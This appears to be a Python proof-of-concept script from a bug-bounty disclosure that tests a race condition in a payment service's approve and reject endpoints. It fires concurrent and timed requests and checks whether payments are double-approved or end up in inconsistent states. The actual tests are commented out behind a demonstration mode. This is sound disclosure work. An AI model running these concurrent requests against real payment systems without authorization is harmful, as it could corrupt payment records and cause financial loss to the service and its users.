#!/usr/bin/env python3
"""
Proof of Concept: Race Condition in Lightspark UMAaaS Payment Approval

Demonstrates how concurrent approve/reject requests can exploit the 5-second
async window to create inconsistent payment states.

Author: Dylan Baker
Date: November 10, 2025
Report: HackerOne #3411198
"""

import asyncio
import aiohttp
import time
from typing import List, Dict

# Configuration
API_BASE = "https://api.lightspark.com"  # Replace with actual endpoint
PAYMENT_ID = "payment_test_123"  # Replace with actual test payment ID
API_KEY = "YOUR_API_KEY_HERE"  # Replace with your API key

async def send_approve_request(session: aiohttp.ClientSession, payment_id: str, request_num: int):
    """Send an approve request"""
    url = f"{API_BASE}/uma/approve"
    headers = {
        "Authorization": f"Bearer {API_KEY}",
        "Content-Type": "application/json"
    }
    payload = {
        "payment_id": payment_id
    }

    start_time = time.time()
    try:
        async with session.post(url, json=payload, headers=headers) as response:
            elapsed = time.time() - start_time
            result = {
                "type": "APPROVE",
                "request_num": request_num,
                "status_code": response.status,
                "elapsed_time": f"{elapsed:.3f}s",
                "response": await response.text()
            }
            print(f"[{request_num}] APPROVE request returned {response.status} in {elapsed:.3f}s")
            return result
    except Exception as e:
        print(f"[{request_num}] APPROVE request failed: {e}")
        return {"type": "APPROVE", "request_num": request_num, "error": str(e)}

async def send_reject_request(session: aiohttp.ClientSession, payment_id: str, request_num: int):
    """Send a reject request"""
    url = f"{API_BASE}/uma/reject"
    headers = {
        "Authorization": f"Bearer {API_KEY}",
        "Content-Type": "application/json"
    }
    payload = {
        "payment_id": payment_id,
        "reason": "Testing concurrent rejection"
    }

    start_time = time.time()
    try:
        async with session.post(url, json=payload, headers=headers) as response:
            elapsed = time.time() - start_time
            result = {
                "type": "REJECT",
                "request_num": request_num,
                "status_code": response.status,
                "elapsed_time": f"{elapsed:.3f}s",
                "response": await response.text()
            }
            print(f"[{request_num}] REJECT request returned {response.status} in {elapsed:.3f}s")
            return result
    except Exception as e:
        print(f"[{request_num}] REJECT request failed: {e}")
        return {"type": "REJECT", "request_num": request_num, "error": str(e)}

async def check_payment_status(session: aiohttp.ClientSession, payment_id: str):
    """Check the final status of a payment"""
    url = f"{API_BASE}/payments/{payment_id}"
    headers = {
        "Authorization": f"Bearer {API_KEY}"
    }

    try:
        async with session.get(url, headers=headers) as response:
            result = await response.json()
            print(f"\nFinal payment status: {result.get('status', 'UNKNOWN')}")
            return result
    except Exception as e:
        print(f"Failed to check payment status: {e}")
        return None

async def race_condition_test_1():
    """
    Test 1: Concurrent APPROVE requests
    Expected: Only one should succeed
    Bug: Multiple approves might succeed due to lack of locking
    """
    print("\n" + "="*70)
    print("TEST 1: Concurrent APPROVE Requests")
    print("="*70)
    print("Sending 5 simultaneous APPROVE requests...")
    print("Expected: Only 1 success, others should fail")
    print("Vulnerable: Multiple approvals succeed\n")

    async with aiohttp.ClientSession() as session:
        tasks = [
            send_approve_request(session, PAYMENT_ID, i)
            for i in range(1, 6)
        ]
        results = await asyncio.gather(*tasks)

        # Analyze results
        success_count = sum(1 for r in results if r.get("status_code") == 200)
        print(f"\n✓ Requests sent: 5")
        print(f"✓ Successful approvals: {success_count}")

        if success_count > 1:
            print("⚠️  VULNERABILITY CONFIRMED: Multiple approvals succeeded!")
        else:
            print("✓ Secure: Only one approval succeeded")

        return results

async def race_condition_test_2():
    """
    Test 2: Concurrent APPROVE + REJECT
    Expected: Payment should be in consistent state (either approved OR rejected)
    Bug: Race condition leads to inconsistent state
    """
    print("\n" + "="*70)
    print("TEST 2: Concurrent APPROVE + REJECT Requests")
    print("="*70)
    print("Sending simultaneous APPROVE and REJECT requests...")
    print("Expected: One succeeds, other fails with clear error")
    print("Vulnerable: Both succeed or inconsistent state\n")

    async with aiohttp.ClientSession() as session:
        # Send approve and reject at the same time
        approve_task = send_approve_request(session, PAYMENT_ID, 1)
        reject_task = send_reject_request(session, PAYMENT_ID, 2)

        results = await asyncio.gather(approve_task, reject_task)

        # Check final state
        await asyncio.sleep(6)  # Wait for async processing to complete
        final_status = await check_payment_status(session, PAYMENT_ID)

        # Analyze
        approve_result = results[0]
        reject_result = results[1]

        both_succeeded = (
            approve_result.get("status_code") == 200 and
            reject_result.get("status_code") == 200
        )

        if both_succeeded:
            print("\n⚠️  VULNERABILITY CONFIRMED: Both approve AND reject succeeded!")
            print("    Payment is in inconsistent state")
        else:
            print("\n✓ Secure: Only one action succeeded")

        return results, final_status

async def race_condition_test_3():
    """
    Test 3: Timing attack within 5-second window
    Expected: Requests after initial action should fail
    Bug: Within 5-second async window, multiple states can be set
    """
    print("\n" + "="*70)
    print("TEST 3: Timing Attack (Within 5-second Async Window)")
    print("="*70)
    print("Sending APPROVE, then rapid REJECT within 5-second window...")
    print("Expected: REJECT should fail (payment already approved)")
    print("Vulnerable: REJECT succeeds, overriding approval\n")

    async with aiohttp.ClientSession() as session:
        # Send approve
        print("Step 1: Sending APPROVE request...")
        approve_result = await send_approve_request(session, PAYMENT_ID, 1)

        # Wait 2 seconds (still within 5-second async window)
        print("Step 2: Waiting 2 seconds (within async window)...")
        await asyncio.sleep(2)

        # Try to reject
        print("Step 3: Sending REJECT request...")
        reject_result = await send_reject_request(session, PAYMENT_ID, 2)

        # Wait for processing
        await asyncio.sleep(4)

        # Check final state
        final_status = await check_payment_status(session, PAYMENT_ID)

        if reject_result.get("status_code") == 200:
            print("\n⚠️  VULNERABILITY CONFIRMED: REJECT succeeded after APPROVE!")
            print("    Payment state was changed within async window")
        else:
            print("\n✓ Secure: REJECT properly failed after APPROVE")

        return approve_result, reject_result, final_status

async def main():
    """Run all race condition tests"""
    print("""
╔═══════════════════════════════════════════════════════════════════════╗
║  Lightspark UMAaaS Race Condition PoC                                 ║
║  Report: HackerOne #3411198                                           ║
║  Vulnerability: Lack of idempotency tokens/locking in payment flow   ║
╚═══════════════════════════════════════════════════════════════════════╝
    """)

    print("\n⚠️  DISCLAIMER: This is a Proof of Concept for authorized security testing.")
    print("    Only run against test payments with proper authorization.\n")

    # Check configuration
    if API_KEY == "YOUR_API_KEY_HERE":
        print("❌ ERROR: Please configure API_KEY in the script")
        print("   Set your Lightspark API key and a test payment ID")
        return

    try:
        # Demonstration mode (no actual API calls)
        print("\n📋 DEMONSTRATION MODE (No actual API calls)")
        print("\nThis PoC demonstrates how to exploit the race condition:")
        print("\n1. Concurrent Requests: Multiple approve/reject sent simultaneously")
        print("2. Async Window: 5-second processing window allows state changes")
        print("3. No Locking: Absence of idempotency tokens or locks")
        print("4. Result: Inconsistent payment states, potential double-processing")

        print("\n" + "="*70)
        print("EXPECTED VULNERABLE BEHAVIOR:")
        print("="*70)
        print("• Multiple concurrent approves → All return 200 OK")
        print("• Approve + Reject simultaneously → Both succeed")
        print("• Final state → Inconsistent or last-write-wins")
        print("• No idempotency tokens → Same request processed multiple times")

        print("\n" + "="*70)
        print("SECURE BEHAVIOR (What should happen):")
        print("="*70)
        print("• Idempotency tokens → Duplicate requests return cached response")
        print("• Database locking → First request locks payment record")
        print("• State validation → Reject attempts on approved payments fail")
        print("• Atomic operations → Payment state transitions are atomic")

        # To actually test (uncomment when ready):
        # await race_condition_test_1()
        # await race_condition_test_2()
        # await race_condition_test_3()

    except Exception as e:
        print(f"\n❌ Error during testing: {e}")

if __name__ == "__main__":
    asyncio.run(main())
